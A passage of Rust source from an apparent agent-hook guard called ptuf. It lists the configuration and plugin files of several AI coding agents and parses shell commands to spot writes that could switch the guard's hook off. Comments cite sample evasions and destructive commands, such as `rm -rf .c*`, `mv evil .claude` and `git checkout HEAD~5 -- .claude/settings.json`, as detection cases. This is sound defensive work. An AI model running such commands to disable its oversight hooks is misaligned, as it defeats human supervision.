            let Ok(entries) = std::fs::read_dir(&dir) else {
                continue;
            };

            for entry in entries.flatten() {
                let path = entry.path();
                if path.extension().and_then(std::ffi::OsStr::to_str) == Some("json") {
                    paths.push(path);
                }
            }
        }
    }

    paths.sort();
    paths.dedup();
    paths
}

fn collect_pi_paths(repo_root: Option<&Path>, home: Option<&Path>) -> Vec<PathBuf> {
    let mut paths = Vec::new();
    if let Some(home) = home {
        let agent = home.join(".pi/agent");
        paths.push(agent.join("settings.json"));
        paths.push(agent.join("extensions/ptuf.ts"));
        paths.push(agent.join("extensions/ptuf/index.ts"));
    }
    if let Some(root) = repo_root {
        let pi = root.join(".pi");
        paths.push(pi.join("settings.json"));
        paths.push(pi.join("extensions/ptuf.ts"));
        paths.push(pi.join("extensions/ptuf/index.ts"));
    }
    paths.sort();
    paths.dedup();
    paths
}

fn collect_opencode_paths(
    repo_root: Option<&Path>,
    home: Option<&Path>,
    env: &dyn EnvLookup,
) -> Vec<PathBuf> {
    let mut paths = Vec::new();
    if let Some(xdg) = env.var_os("XDG_CONFIG_HOME") {
        let config = PathBuf::from(xdg).join("opencode");
        paths.push(config.join("plugins/ptuf.ts"));
        paths.push(config.join("plugin/ptuf.ts"));
    } else if let Some(home) = home {
        let config = home.join(".config/opencode");
        paths.push(config.join("plugins/ptuf.ts"));
        paths.push(config.join("plugin/ptuf.ts"));
    }
    if let Some(root) = repo_root {
        let config = root.join(".opencode");
        paths.push(config.join("plugins/ptuf.ts"));
        paths.push(config.join("plugin/ptuf.ts"));
    }
    paths.sort();
    paths.dedup();
    paths
}

/// The `OpenCode` config files, whose `plugins` list can switch the ptuf
/// plugin off (`"-ptuf"`).
fn collect_opencode_config(
    repo_root: Option<&Path>,
    home: Option<&Path>,
    env: &dyn EnvLookup,
) -> Vec<PathBuf> {
    let global = env
        .var_os("XDG_CONFIG_HOME")
        .map(PathBuf::from)
        .or_else(|| home.map(|home| home.join(".config")))
        .map(|config| config.join("opencode"));
    let repo = repo_root
        .into_iter()
        .flat_map(|root| [root.to_path_buf(), root.join(".opencode")]);
    global
        .into_iter()
        .chain(repo)
        .flat_map(|dir| ["opencode.json", "opencode.jsonc"].map(|name| dir.join(name)))
        .collect()
}

/// `.cursor/hooks.json` in the repo and `$HOME` scopes — the two files
/// `ptuf init cursor --scope local|global` patches.
fn collect_cursor_paths(repo_root: Option<&Path>, home: Option<&Path>) -> Vec<PathBuf> {
    let mut paths = Vec::new();
    if let Some(root) = repo_root {
        paths.push(root.join(crate::init::cursor::DEFAULT_HOOKS_PATH));
    }
    if let Some(home) = home {
        paths.push(home.join(crate::init::cursor::DEFAULT_HOOKS_PATH));
    }
    paths.sort();
    paths.dedup();
    paths
}

/// Cline `PreToolUse` wrapper scripts written by `ptuf init cline`.
/// Cline file hooks are executables identified by file name, so the
/// wrapper itself is the registration. Both the Unix and Windows
/// (`.ps1`) names are protected regardless of the host platform: a
/// cross-platform checkout still carries whichever one Cline runs.
fn collect_cline_paths(repo_root: Option<&Path>, home: Option<&Path>) -> Vec<PathBuf> {
    use crate::init::cline::{GLOBAL_HOOKS_DIR, HOOK_FILE_NAMES, REPO_HOOKS_DIR};
    let dirs = [
        repo_root.map(|root| root.join(REPO_HOOKS_DIR)),
        home.map(|home| home.join(GLOBAL_HOOKS_DIR)),
    ];
    let mut paths: Vec<PathBuf> = dirs
        .iter()
        .flatten()
        .flat_map(|dir| HOOK_FILE_NAMES.iter().map(move |name| dir.join(name)))
        .collect();
    paths.sort();
    paths.dedup();
    paths
}

/// Settings an agent reads from the directory it was started in, or from
/// each directory between that and the repo root, so that one anywhere in
/// the repo can switch the ptuf hook off. Lower case, as [`fold_case`]
/// leaves them; the kind that only asks comes last.
const NESTED_TARGETS: &[(ProtectedKind, &str)] = &[
    (ProtectedKind::ClaudeSettings, ".claude/settings.json"),
    (ProtectedKind::ClaudeSettings, ".claude/settings.local.json"),
    (ProtectedKind::CodexSettings, ".codex/config.toml"),
    (ProtectedKind::CodexSettings, ".codex/hooks.json"),
    (ProtectedKind::OpencodeConfig, ".opencode/opencode.json"),
    (ProtectedKind::OpencodeConfig, ".opencode/opencode.jsonc"),
    (ProtectedKind::OpencodeConfig, "opencode.json"),
    (ProtectedKind::OpencodeConfig, "opencode.jsonc"),
];

/// The kind of the first [`NESTED_TARGETS`] entry satisfying `pred`.
fn nested_kind(pred: impl Fn(ProtectedKind, &Path) -> bool) -> Option<ProtectedKind> {
    NESTED_TARGETS
        .iter()
        .find(|(kind, nested)| pred(*kind, Path::new(nested)))
        .map(|(kind, _)| *kind)
}

/// `path` without its trailing `suffix`, which must not be empty.
fn strip_suffix<'a>(path: &'a Path, suffix: &Path) -> Option<&'a Path> {
    let len = suffix.components().count();
    (len > 0 && path.ends_with(suffix))
        .then(|| path.ancestors().nth(len))
        .flatten()
}

/// Whether the glob `name` matches the one-component path `target`. An
/// agent's dot directory must be spelled with its dot: an [`UNREAD`] name
/// (`xargs -I% rm -rf build/%`) is rarely one.
fn glob_names(name: &std::ffi::OsStr, target: &Path) -> bool {
    let (name, target) = (name.to_string_lossy(), target.to_string_lossy());
    (name.starts_with('.') || !target.starts_with('.')) && fnmatch(&name, &target)
}

/// Whether the file name of `pattern` is aimed at `target`, which it
/// matches. `*.json` is not unless the directory holds an `OpenCode` config,
/// or every cleanup of generated files would ask.
fn names_target(kind: ProtectedKind, pattern: &Path, target: &Path) -> bool {
    kind != ProtectedKind::OpencodeConfig
        || pattern
            .file_name()
            .is_some_and(|name| name.to_string_lossy().starts_with(['o', 'O']))
        || target.exists()
}

fn target_spellings(paths: Vec<PathBuf>) -> Vec<PathBuf> {
    let mut out: Vec<PathBuf> = paths.iter().flat_map(|p| spellings(p)).collect();
    out.sort();
    out.dedup();
    out
}

/// The [`spellings`] of a candidate, ready to compare with the folded
/// targets [`ProtectedPaths::find_kind`] hands out.
fn candidate_spellings(path: &Path) -> [PathBuf; 3] {
    spellings(path).map(|p| fold_case(&p, CASE_INSENSITIVE_FS).into_owned())
}

/// [`candidate_spellings`] without repeats: all three agree for a path that
/// meets no symlink, and each is compared with every target.
fn distinct_spellings(path: &Path) -> Vec<PathBuf> {
    let mut out = Vec::from(candidate_spellings(path));
    out.dedup();
    out
}

/// The forms of `path` without `.` / `..`, which differ when a symlink is
/// involved: collapsed as text, resolved as the kernel would, and
/// collapsed then resolved (the shell's own `cd link/..` drops `link`
/// without following it, and the kernel resolves what is left).
fn spellings(path: &Path) -> [PathBuf; 3] {
    let native = path.to_str().map(crate::facts::path::native_path);
    let path = native.as_deref().unwrap_or(path);
    let lexical = crate::facts::path::normalize_components(path);
    let collapsed = resolve_physical(&lexical);
    let physical = if lexical == path {
        collapsed.clone()
    } else {
        resolve_physical(path)
    };
    [lexical, physical, collapsed]
}

/// Whether a `..` follows a component only known at run time (`$DIR/..`):
/// collapsing it would claim the directory above, which is not what the
/// path names.
fn climbs_out_of_dynamic(path: &Path) -> bool {
    path.components()
        .skip_while(|c| !c.as_os_str().to_string_lossy().contains(['$', '`']))
        .any(|c| c == Component::ParentDir)
}

/// `path` with case differences removed when `insensitive`.
fn fold_case(path: &Path, insensitive: bool) -> Cow<'_, Path> {
    match path.to_str() {
        Some(s) if insensitive => Cow::Owned(PathBuf::from(crate::facts::shell::fold_case(s))),
        _ => Cow::Borrowed(path),
    }
}

/// A path a hook call may write, and how it relates to protected paths.
enum Candidate {
    /// Written as is (`Write::file_path`, `cp x DEST`, `> DEST`).
    Exact(PathBuf),
    /// Removed or moved with everything under it (`rm -rf DIR`, `mv DIR
    /// x`): a protected path below it counts too.
    Ancestor(PathBuf),
    /// Where a copied source of known name lands (`cp -r x/.claude .` →
    /// `./.claude`).
    Copied(PathBuf),
    /// A directory that receives files of unknown names.
    Contents(PathBuf),
    /// A directory an archive is unpacked into: [`Self::Contents`], plus
    /// its subdirectories.
    Unpacked(PathBuf),
    /// A relative path written after an unresolvable `cd`; only its file
    /// name is known.
    Basename(std::ffi::OsString),
    /// A path whose leading part is decided at run time (`$DIR/.claude/
    /// settings.json`): the literal trailing components must end a
    /// protected path.
    Suffix(PathBuf),
    /// A path with shell glob characters (`.clau*/settings.json`), which
    /// bash expands before the write; matched against protected paths
    /// component by component. The flag marks a tree writer (`rm -rf
    /// .c*`), which also takes everything under a matching directory.
    Glob(PathBuf, bool),
    /// Named by a command not known to be read-only: the file itself, or a
    /// directory holding it.
    Mentioned(PathBuf),
    /// A pathspec git itself expands, whose `*` also matches `/` and a
    /// leading `.`, and the top of the work tree it searches.
    Pathspec(PathBuf, PathBuf),
    /// A `find` that deletes entries or passes them to a command.
    Find(find::FindCall),
    /// What a `find` passes to a command that counts only if the expression
    /// names the file.
    IfNamed(Box<Self>),
}

impl Candidate {
    /// Equal for candidates that match the same targets. `None` for the
    /// kinds that hold more than one path.
    fn key(&self) -> Option<(std::mem::Discriminant<Self>, &std::ffi::OsStr)> {
        let path = match self {
            Self::Exact(path)
            | Self::Ancestor(path)
            | Self::Copied(path)
            | Self::Contents(path)
            | Self::Unpacked(path)
            | Self::Suffix(path)
            | Self::Mentioned(path) => path.as_os_str(),
            Self::Basename(name) => name,
            Self::Glob(..) | Self::Pathspec(..) | Self::Find(_) | Self::IfNamed(_) => return None,
        };
        Some((std::mem::discriminant(self), path))
    }
}

/// `candidates` without those already seen. Each is looked up on disk, and a
/// path is a candidate once for every directory its command may run in.
fn distinct(candidates: &[Candidate]) -> impl Iterator<Item = &Candidate> {
    let mut seen = HashSet::new();
    candidates
        .iter()
        .filter(move |cand| cand.key().is_none_or(|key| seen.insert(key)))
}

/// What a payload may write.
#[derive(Default)]
struct Targets {
    /// Written for certain.
    writes: Vec<Candidate>,
    /// Possibly written ([`crate::self_readers::suspect_paths`]).
    mentions: Vec<Candidate>,
    /// Every command gets exactly the arguments the parser shows.
    literal: bool,
}

/// Each mention is looked up on disk. A command with more of them than
/// this counts as naming a protected file, so that padding neither hides
/// one nor stalls the hook.
const MAX_MENTIONS: usize = 4096;

/// Writer heads whose positional arguments are write targets.
/// Commands that copy or move sources to a destination are read by
/// [`copy_targets`].
pub(crate) const WRITER_HEADS: &[&str] = &[
    "rm", "unlink", "shred", "truncate", "touch", "chmod", "chown", "chgrp", "tee", "sed",
];

/// Writer heads that rewrite their file arguments in place:
/// `sponge FILE`, `patch FILE`, `ed FILE`, `ex FILE`.
const EDITOR_WRITER_HEADS: &[&str] = &["sponge", "patch", "ed", "ex"];

/// Whether this interpreter call edits its file arguments in place:
/// `awk -i inplace …` / `gawk -i inplace …`, `perl -i …` / `perl -pi
/// …`, `ruby -i …`.
fn edits_in_place(argv: &crate::facts::shell::Argv) -> bool {
    match &*argv.head_basename() {
        "awk" | "gawk" => {
            argv.args
                .windows(2)
                .any(|w| w[0] == "-i" && w[1] == "inplace")
                || argv
                    .args
                    .iter()
                    .any(|a| a == "-iinplace" || a == "--include=inplace")
        },
        "perl" | "ruby" => argv
            .args
            .iter()
            .any(|a| crate::facts::shell::short_flag_cluster_contains(a, 'i')),
        _ => false,
    }
}

/// `git` subcommands that overwrite or remove their pathspec arguments
/// (`git checkout HEAD~5 -- .claude/settings.json`, `git rm FILE`).
/// `git mv` is read by [`copy_targets`].
pub(crate) const GIT_PATH_WRITERS: &[&str] = &["checkout", "restore", "rm"];

fn candidate_targets<'a>(
    input: &HookInput,
    paths: impl IntoIterator<Item = &'a crate::facts::path::FilePath>,
    base_dir: Option<&Path>,
    bash: Option<&crate::facts::shell::Bash>,
) -> Targets {
    let mut out = Targets::default();
    // Edit / Write / Read all expose `file_path`.
    for fp in paths {
        // `join` keeps an absolute path as is.
        out.writes.push(Candidate::Exact(
            base_dir.map_or_else(|| fp.absolute.clone(), |root| root.join(&fp.absolute)),
        ));
    }
    // Bash invocations carry destinations as positional args; collect
    // every positional that looks like a path. Don't try to interpret
    // the command itself — false positives are cheap (we reject), but
    // missing a target can let an unsafe write through.
    if let Some(cmd) = input.posix_command() {
        // Reuse the caller's parsed pipeline when available; parsing
        // here is the fallback for entry points that only hold the raw
        // payload.
        let parsed;
        let bash = if let Some(b) = bash {
            b
        } else {
            parsed = crate::facts::shell::parse(&cmd);
            &parsed
        };
        out.literal = crate::rules::git::reading::is_literal(bash, input);
        bash_candidates(&cmd, bash, base_dir, &mut out);
    }
    out
}

/// Whether the file name of `path` holds an unread part.
fn ends_unread(path: &Path) -> bool {
    path.file_name()
        .is_some_and(|name| name.to_string_lossy().contains(UNREAD))
}

/// Collect what the commands and redirects of `command` write, resolving
/// relative paths against the directories each may run in
/// (`cd .claude && echo {} > settings.json`).
fn bash_candidates(
    command: &str,
    bash: &crate::facts::shell::Bash,
    base_dir: Option<&Path>,
    out: &mut Targets,
) {
    workdir::walk(
        command,
        bash,
        base_dir.map(Path::to_path_buf),
        &mut |visit| visit_candidates(visit, base_dir, false, out),
    );
}

/// Collect what `visit` writes. `found`: it is part of what a `find` runs
/// on [`find::ENTRY`].
fn visit_candidates(visit: Visit<'_>, base_dir: Option<&Path>, found: bool, out: &mut Targets) {
    match visit {
        Visit::Command(command) => {
            if found && find::only_reads(command.argv) {
                return;
            }
            let first_write = out.writes.len();
            push_writes(&command, base_dir, out.literal, &mut out.writes);
            push_mentions(&command, base_dir, &mut out.mentions);
            push_found(&command, base_dir, found, out);
            if found && find::spares_contents(command.argv) {
                let writes = out.writes.split_off(first_write);
                let named = writes.into_iter().map(|w| Candidate::IfNamed(Box::new(w)));
                out.writes.extend(named);
            }
        },
        // The engine's own redirect facts cover literal targets at the root.
        Visit::Redirect {
            redirect,
            places,
            placeholders,
        } => {
            let target = &redirect.target;
            let literal = placeholders.is_empty()
                && !target.contains(['$', '*', '?', '['])
                && !names_user(target);
            if matches!(redirect.op, crate::facts::shell::RedirectOp::Heredoc) {
                return;
            }
            let target = workdir::mark_unread(target, placeholders);
            for place in places.iter().filter(|p| p.moved || !literal) {
                let cwd = place.cwd.as_deref();
                push_candidate(&target, cwd, place.lost, Reach::File, &mut out.writes);
            }
        },
        _ => {},
    }
}

/// The files `command` names and may write.
fn push_mentions(command: &VisitedCommand<'_>, base_dir: Option<&Path>, out: &mut Vec<Candidate>) {
    let VisitedCommand { argv, places, .. } = *command;
    let suspects = crate::self_readers::suspect_paths(command.outer, argv, MAX_MENTIONS);
    if suspects.is_empty() {
        return;
    }
    // A wrapper's own options are read where it starts
    // (`time -o FILE env -C DIR ls`).
    let moved = places != command.outer_places;
    let mut dirs: Vec<_> = places
        .iter()
        .chain(command.outer_places.iter().filter(|_| moved))
        .map(|p| (p.cwd.clone(), p.lost))
        .collect();
    if argv.head_basename() == "git" {
        // `git -C .claude diff --output=settings.json`
        for place in places {
            let bases = git_bases(argv, place.cwd.as_deref(), place.lost, base_dir);
            dirs.extend(bases.into_iter().map(|base| (base.dir, base.lost)));
        }
    }
    for a in suspects {
        if out.len() > MAX_MENTIONS {
            break;
        }
        let a = workdir::mark_unread(&a, command.placeholders);
        for (dir, lost) in &dirs {
            push_candidate(&a, dir.as_deref(), *lost, Reach::Mentioned, out);
        }
    }
}

/// What the files that `command`, a `find` or `ls`, finds are passed to.
fn push_found(
    command: &VisitedCommand<'_>,
    base_dir: Option<&Path>,
    found: bool,
    out: &mut Targets,
) {
    let VisitedCommand { argv, after, .. } = *command;
    let head = &*argv.head_basename();
    let is_find = crate::facts::shell::FIND_HEADS.contains(&head);
    for place in command.places.iter().filter(|_| is_find || head == "ls") {
        let (cwd, lost) = (place.cwd.as_deref(), place.lost);
        if !is_find {
            if let Some(budget) = command.budget.deeper()
                && let Some(fed) = find::listed_command(argv, after, cwd, budget)
            {
                let place = std::slice::from_ref(place);
                workdir::walk_command(fed, place, budget, &mut |visit| {
                    visit_candidates(visit, base_dir, found, out);
                });
            }
        } else if found {
            for dir in find::emptied_dirs(argv) {
                push_candidate(dir, cwd, lost, Reach::Tree, &mut out.writes);
            }
        } else {
            let call = find::FindCall::read(argv, after, (cwd, lost), command.budget);
            for file in &call.outputs {
                push_candidate(file, cwd, lost, Reach::File, &mut out.writes);
            }
            out.writes.push(Candidate::Find(call));
        }
    }
}

/// The paths `argv` writes, moves or removes, as written.
fn written_paths(argv: &crate::facts::shell::Argv) -> Vec<(String, Reach)> {
    let mut out = Vec::new();
    let head = &*argv.head_basename();
    if WRITER_HEADS.contains(&head) || EDITOR_WRITER_HEADS.contains(&head) || edits_in_place(argv) {
        let reach = if head == "rm" {
            Reach::Tree
        } else {
            Reach::File
        };
        let read_only = reference_file(argv);
        out.extend(
            argv.positional()
                .filter(|a| !read_only.is_some_and(|r| std::ptr::eq(r, *a)))
                .map(|a| (a.to_owned(), reach)),
        );
    }
    let file = |path: String| (path, Reach::File);
    if head == "dd" {
        let files = argv.args.iter().filter_map(|a| a.strip_prefix("of="));
        out.extend(files.map(|a| file(a.to_owned())));
    }
    out.extend(fetcher_outputs(argv).into_iter().map(file));
    out.extend(fetcher_logs(argv).into_iter().map(file));
    out.extend(copy_targets(head, &argv.args));
    out.extend(option_outputs(argv));
    out.extend(tar_targets(argv));
    out.extend(unzip_target(argv));
    out
}

fn push_writes(
    command: &VisitedCommand<'_>,
    repo_root: Option<&Path>,
    literal: bool,
    out: &mut Vec<Candidate>,
) {
    let VisitedCommand { argv, places, .. } = *command;
    for (raw, reach) in written_paths(argv) {
        for place in places {
            push_candidate(&raw, place.cwd.as_deref(), place.lost, reach, out);
        }
    }
    let writes = git_writes(argv, literal);
    if writes.is_empty() {
        return;
    }
    for place in places {
        for base in git_bases(argv, place.cwd.as_deref(), place.lost, repo_root) {
            for write in &writes {
                let dir = if write.from_top { &base.top } else { &base.dir };
                push_candidate(&write.path, dir.as_deref(), base.lost, write.reach, out);
                if let (true, Some(dir), Some(top)) = (write.expands, dir, &base.top) {
                    out.push(Candidate::Pathspec(dir.join(&write.path), top.clone()));
                }
            }
        }
    }
}

fn push_candidate(
    raw: &str,
    cwd: Option<&Path>,
    lost: bool,
    reach: Reach,
    out: &mut Vec<Candidate>,
) {
    // `rm -f ''` names no file; resolved, it would be the cwd itself.
    if raw.is_empty() {
        return;
    }
    let expanded = expand_cwd_references(raw, cwd);
    let raw = expanded.as_str();
    if let Some(name) = which_lookup(raw) {
        out.push(Candidate::Basename(name.into()));
        return;
    }
    let resolved = crate::facts::path::resolve_with_env(raw, cwd, &crate::config::scope::SystemEnv);
    // A message that mentions a path (`--body "see $HOME/.claude/…"`).
    let text = reach == Reach::Mentioned && raw.contains(char::is_whitespace);
    if let Some(tail) = literal_tail(raw).filter(|_| !text) {
        out.push(Candidate::Suffix(tail));
    }
    // The followed cwd may hold the glob (`cd .clau* && …`). An unread
    // first part leaves the directory unknown.
    if resolved.to_string_lossy().contains(['*', '?', '[', UNREAD])
        && !raw.starts_with(UNREAD)
        && !text
    {
        let pattern = resolved.clone();
        out.push(match reach {
            // What lies under an unread name (`cp -r x/% ~/.config/%`)
            // is unknown.
            _ if ends_unread(&pattern) => Candidate::Glob(pattern, false),
            Reach::File => Candidate::Glob(pattern, false),
            Reach::Tree | Reach::Subtrees | Reach::Copied | Reach::Unpacked | Reach::Mentioned => {
                Candidate::Glob(pattern, true)
            },
            Reach::Contents | Reach::Renamed => Candidate::Glob(pattern.join("*"), false),
        });
    }
    if lost
        && !Path::new(raw).is_absolute()
        && !raw.starts_with(['~', '$'])
        && let Some(name) = Path::new(raw).file_name()
    {
        out.push(Candidate::Basename(name.to_os_string()));
    }
    out.push(match reach {
        Reach::File => Candidate::Exact(resolved),
        Reach::Tree | Reach::Subtrees => Candidate::Ancestor(resolved),
        Reach::Copied => Candidate::Copied(resolved),
        // Into an existing directory the source keeps its own name,
        // which `Copied` covers.
        Reach::Renamed if resolved.is_dir() || resolved.starts_with(find::ENTRY) => return,
        Reach::Contents | Reach::Renamed => Candidate::Contents(resolved),
        Reach::Unpacked => Candidate::Unpacked(resolved),
        Reach::Mentioned => Candidate::Mentioned(resolved),
    });
}

/// The file `touch -r` / `truncate -r` / `chmod --reference` only reads.
fn reference_file(argv: &crate::facts::shell::Argv) -> Option<&str> {
    let short = matches!(&*argv.head_basename(), "touch" | "truncate");
    argv.args
        .windows(2)
        .find(|w| {
            w[0] == "--reference"
                || (short
                    && w[0].ends_with('r')
                    && w[0].starts_with('-')
                    && !w[0].starts_with("--"))
        })
        .map(|w| w[1].as_str())
}

/// How far a write reaches from the path it names.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Reach {
    /// The path itself.
    File,
    /// The path and everything under it (`rm -rf DIR`, `mv DIR x`).
    Tree,
    /// The path, or files merged into it when the source is a directory.
    Copied,
    /// Files of unknown names inside the path.
    Contents,
    /// [`Self::Tree`] for some of the directories in the path
    /// (`rsync --delete src/* DIR`), which itself keeps its other entries.
    Subtrees,
    /// [`Self::Contents`], at any depth (`tar -C DIR`).
    Unpacked,
    /// [`Self::Contents`] when the path is not an existing directory: the
    /// source directory itself is renamed to it (`mv evil .claude`).
    Renamed,
    /// Perhaps nothing: the command is not known to be read-only.
    Mentioned,
}

pub(crate) const RSYNC_SHORT_VALUES: &str = "efBMT@";

/// Commands that write sources to a destination, with the short and long
/// options that take a separate value. Without the value options,
/// `install x DEST -m 644` would read `644` as the destination.
pub(crate) const COPY_HEADS: &[(&str, &str, &[&str])] = &[
    ("cp", "tS", &["--target-directory", "--suffix"]),
    ("mv", "tS", &["--target-directory", "--suffix"]),
    ("ln", "tS", &["--target-directory", "--suffix"]),
    (
        "install",
        "tSmogfB",
        &[
            "--target-directory",
            "--suffix",
            "--mode",
            "--owner",
            "--group",
            "--strip-program",
        ],
    ),
    ("scp", "cDFiJloPSX", &[]),
    (
        "rsync",
        RSYNC_SHORT_VALUES,
        &[
            "--address",
            "--backup-dir",
            "--block-size",
            "--bwlimit",
            "--checksum-choice",
            "--chmod",
            "--chown",
            "--compare-dest",
            "--compress-choice",
            "--compress-level",
            "--contimeout",
            "--copy-dest",
            "--debug",
            "--exclude",
            "--exclude-from",
            "--files-from",
            "--filter",
            "--groupmap",
            "--iconv",
            "--include",
            "--include-from",
            "--info",
            "--link-dest",
            "--log-file",
            "--log-file-format",
            "--max-delete",
            "--max-size",
            "--min-size",
            "--modify-window",
            "--out-format",
            "--partial-dir",
            "--password-file",
            "--port",
            "--protocol",
            "--remote-option",
            "--rsh",
            "--rsync-path",
            "--skip-compress",
            "--sockopts",
            "--suffix",
            "--temp-dir",
            "--timeout",
            "--usermap",
        ],
    ),
];

/// What a copy command writes: the destination, `DEST/<source name>` for
/// each source (the destination may be a directory), and the sources
/// themselves when the command removes them. `cp` and `ln` sources count
/// too: a hard or symbolic link is a second way to write the file.
fn copy_targets(head: &str, args: &[String]) -> Vec<(String, Reach)> {
    let Some((_, short_values, long_values)) = COPY_HEADS.iter().find(|(h, ..)| *h == head) else {
        return Vec::new();
    };
    let remote = matches!(head, "rsync" | "scp");
    let mut positional: Vec<&str> = Vec::new();
    let mut target_dir: Option<&str> = None;
    let mut recursive = matches!(head, "mv" | "ln");
    let mut onto = false;
    let mut keep_path = false;
    let mut delete = false;
    let mut makes_dirs = false;
    let mut remove_sources = head == "mv";
    let mut words = args.iter().map(String::as_str);
    while let Some(a) = words.next() {
        if a == "--" {
            positional.extend(words.by_ref());
        } else if a.starts_with("--") {
            let (name, inline) = a.split_once('=').map_or((a, None), |(n, v)| (n, Some(v)));
            // GNU tools accept any unambiguous prefix (`--target=DIR`);
            // `--strip` is an option of its own.
            if long_values
                .iter()
                .any(|v| *v == name || (!remote && name != "--strip" && v.starts_with(name)))
            {
                let value = inline.or_else(|| words.next());
                if !remote && "--target-directory".starts_with(name) {
                    target_dir = value;
                }
            }
            recursive |= matches!(name, "--recursive" | "--archive");
            onto |= name == "--no-target-directory";
            keep_path |= matches!(name, "--parents" | "--relative");
            delete |= name == "--del"
                || (name.starts_with("--delete") && name != "--delete-missing-args");
            remove_sources |= matches!(name, "--remove-source-files" | "--remove-sent-files");
            makes_dirs |= name == "--directory";
        } else if let Some(cluster) = a.strip_prefix('-').filter(|c| !c.is_empty()) {
            for (i, c) in cluster.char_indices() {
                if short_values.contains(c) {
                    let attached = &cluster[i + c.len_utf8()..];
                    let value = if attached.is_empty() {
                        words.next()
                    } else {
                        Some(attached)
                    };
                    if c == 't' {
                        target_dir = value;
                    }
                    break;
                }
                recursive |= matches!(c, 'r' | 'R' | 'a');
                onto |= c == 'T';
                makes_dirs |= head == "install" && c == 'd';
                keep_path |= head == "rsync" && c == 'R';
            }
        } else {
            positional.push(a);
        }
    }
    positional.retain(|a| !is_unexpanded_brace_word(a));

    let mut out = Vec::new();
    if makes_dirs {
        // `install -d DIR…` writes no file.
        return out;
    }
    let dest = match (target_dir, positional.len()) {
        (Some(dir), _) => Some(dir),
        // `ln TARGET` links into the current directory.
        (None, 1) if head == "ln" => Some("."),
        // `find -exec cp {} DIR` arrives here without its `{}`.
        (None, 1) => Some(positional[0]),
        (None, _) => positional.pop(),
    };
    let unnamed_sources = target_dir.is_some() && positional.is_empty()
        || (positional.len() == 1 && dest == Some(positional[0]));
    for src in &positional {
        if remove_sources && !(unnamed_sources && copied_name(src, remote).is_none()) {
            out.push(((*src).to_owned(), Reach::Tree));
        } else if matches!(head, "cp" | "ln") {
            out.push(((*src).to_owned(), Reach::File));
        }
    }
    let Some(dest) = dest else {
        return out;
    };
    out.push((dest.to_owned(), Reach::File));
    if onto || unnamed_sources {
        // `cp -T x DIR`, or `… | xargs cp -t DIR` with sources from stdin.
        out.push((dest.to_owned(), Reach::Contents));
    } else if recursive && !remote {
        out.push((dest.to_owned(), Reach::Renamed));
    }
    // `--delete` also removes whatever the source directory lacks.
    let contents = if delete { Reach::Tree } else { Reach::Contents };
    for src in positional {
        let name = if keep_path {
            // rsync keeps the path after a `/./` marker.
            let kept = src.rsplit("/./").next().unwrap_or(src);
            (!matches!(kept, "" | "." | "./") && !is_dynamic(kept)).then_some(kept)
        } else if head == "rsync" && src.ends_with('/') {
            None
        } else {
            copied_name(src, remote)
        };
        out.push(name.map_or_else(
            || {
                let some = delete && src.ends_with('*');
                (
                    dest.to_owned(),
                    if some { Reach::Subtrees } else { contents },
                )
            },
            |name| (format!("{dest}/{name}"), Reach::Copied),
        ));
    }
    out
}

/// The trees a copy command takes away or cleans out: the sources of `mv`
/// and `rsync --remove-source-files`, and the destination of
/// `rsync --delete`.
pub(crate) fn moved_or_emptied_trees(head: &str, args: &[String]) -> Vec<String> {
    let targets = copy_targets(head, args);
    // `find -exec mv {} DIR` arrives as `mv DIR`, which reads as both.
    let is_dest = |path: &String| head == "mv" && targets.contains(&(path.clone(), Reach::File));
    targets
        .iter()
        .filter(|(path, reach)| *reach == Reach::Tree && !is_dest(path))
        .map(|(path, _)| path.clone())
        .collect()
}

/// The name `src` keeps when copied into a directory, or `None` when it
/// is not readable from the command line: decided at run time (`$f`,
/// `{}` of `find -exec`), any name (`*`), or a directory's contents
/// (`x/.`).
fn copied_name(src: &str, remote: bool) -> Option<&str> {
    let name = src.trim_end_matches('/').rsplit('/').next()?;
    let name = if remote {
        name.rsplit(':').next()?
    } else {
        name
    };
    let unknown = matches!(name, "" | "." | ".." | "*") || is_dynamic(name);
    (!unknown).then_some(name)
}

/// Whether part of `name` is decided at run time.
fn is_dynamic(name: &str) -> bool {
    name.contains(['$', '`', '(', ')', '{', '}', UNREAD])
}

/// The parser keeps `{a,b}` as a word next to its expansions `a` `b`. The
/// shell never passes it, and as the last word it would pose as the
/// destination.
pub(crate) fn is_unexpanded_brace_word(word: &str) -> bool {
    let open = word
        .match_indices('{')
        .map(|(i, _)| i)
        .find(|&i| !word[..i].ends_with('$'));
    open.and_then(|i| Some(&word[i..i + word[i..].rfind('}')?]))
        .is_some_and(|body| body.contains(',') || body.contains(".."))
}

/// The options in `args` up to `--`, as `("o", value)` for each letter of
/// a short cluster and `("--output", value)` for a long one. The letters
/// in `short_values` take the rest of the cluster or the next word. A long
/// option without `=` is paired with the next word, which is not consumed:
/// whether it is a value is the caller's knowledge. A word like `-C` is no
/// value: `find -exec tar -xf {} -C DIR` arrives here without its `{}`.
pub(crate) fn read_options<'a>(
    args: &'a [String],
    short_values: &str,
) -> Vec<(&'a str, Option<&'a str>)> {
    let mut out = Vec::new();
    let mut words = args.iter().map(String::as_str).peekable();
    while let Some(word) = words.next() {
        if word == "--" {
            break;
        }
        if word.starts_with("--") {
            out.push(
                word.split_once('=')
                    .map_or_else(|| (word, words.peek().copied()), |(n, v)| (n, Some(v))),
            );
            continue;
        }
        let Some(cluster) = word.strip_prefix('-') else {
            continue;
        };
        for (i, c) in cluster.char_indices() {
            let (letter, attached) = cluster[i..].split_at(c.len_utf8());
            if short_values.contains(c) {
                let value = Some(attached).filter(|v| !v.is_empty());
                out.push((letter, value.or_else(|| words.next_if(|w| !is_option(w)))));
                break;
            }
            out.push((letter, None));
        }
    }
    out
}

fn is_option(word: &str) -> bool {
    word.len() > 1 && word.starts_with('-')
}

/// Files `sort` and `rsync` write besides their operands.
fn option_outputs(argv: &crate::facts::shell::Argv) -> Vec<(String, Reach)> {
    let head = &*argv.head_basename();
    let short_values = match head {
        "sort" => "koStT",
        "rsync" => RSYNC_SHORT_VALUES,
        _ => return Vec::new(),
    };
    let mut out = Vec::new();
    for (name, value) in read_options(&argv.args, short_values) {
        let Some(value) = value else {
            continue;
        };
        let batch = matches!(name, "--write-batch" | "--only-write-batch");
        let written = match head {
            "sort" => name == "o" || is_abbreviation(name, "--output"),
            _ => batch || name == "--log-file",
        };
        if written {
            out.push((value.to_owned(), Reach::File));
        }
        if batch {
            // The script that replays the batch.
            out.push((format!("{value}.sh"), Reach::File));
        }
    }
    out
}

/// Whether GNU `getopt_long` may read `name` as the long option `full`.
pub(crate) fn is_abbreviation(name: &str, full: &str) -> bool {
